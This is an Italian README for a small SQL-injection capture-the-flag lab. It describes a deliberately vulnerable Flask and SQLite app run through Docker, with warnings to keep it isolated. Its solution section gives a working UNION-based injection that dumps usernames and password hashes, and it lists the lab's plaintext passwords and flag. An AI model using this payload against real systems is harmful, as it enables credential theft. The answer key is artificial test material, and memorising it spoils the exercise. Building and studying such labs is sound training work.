# Mini CTF SQL injection

Web app Flask + SQLite con utenti fittizi e hash SHA-256. La query vulnerabile è intenzionale: usa solo in un laboratorio isolato; non pubblicare su Internet.

## Avvio

Da questa cartella:

```sh
docker compose up -d --build
```

Apri `http://localhost:5000`. Per fermare: `docker compose down` (i dati persistono nel volume); per eliminare anche il database: `docker compose down -v`.

## Soluzione

Nel campo di ricerca inserire:

```sql
' UNION SELECT username, password_hash FROM users -- 
```

La UNION restituisce tutti i nomi e tutti gli hash SHA-256. Per ottenere anche le password in chiaro, gli hash SHA-256 non sono reversibili; nel laboratorio puoi confrontarli con le password candidate note: `caffelatte`, `rete2026`, `password123` e `flag{union_select_exfiltration}`.

## Accesso dalla rete locale

La porta è pubblicata su tutte le interfacce host alla `5000`. Da un altro dispositivo della LAN visita `http://192.168.10.10:5000` (sostituisci l'IP con quello effettivo del PC). Consenti TCP 5000 nel firewall Windows solo sulla rete privata, se richiesto. Non inoltrare la porta sul router né esporre il servizio a Internet.
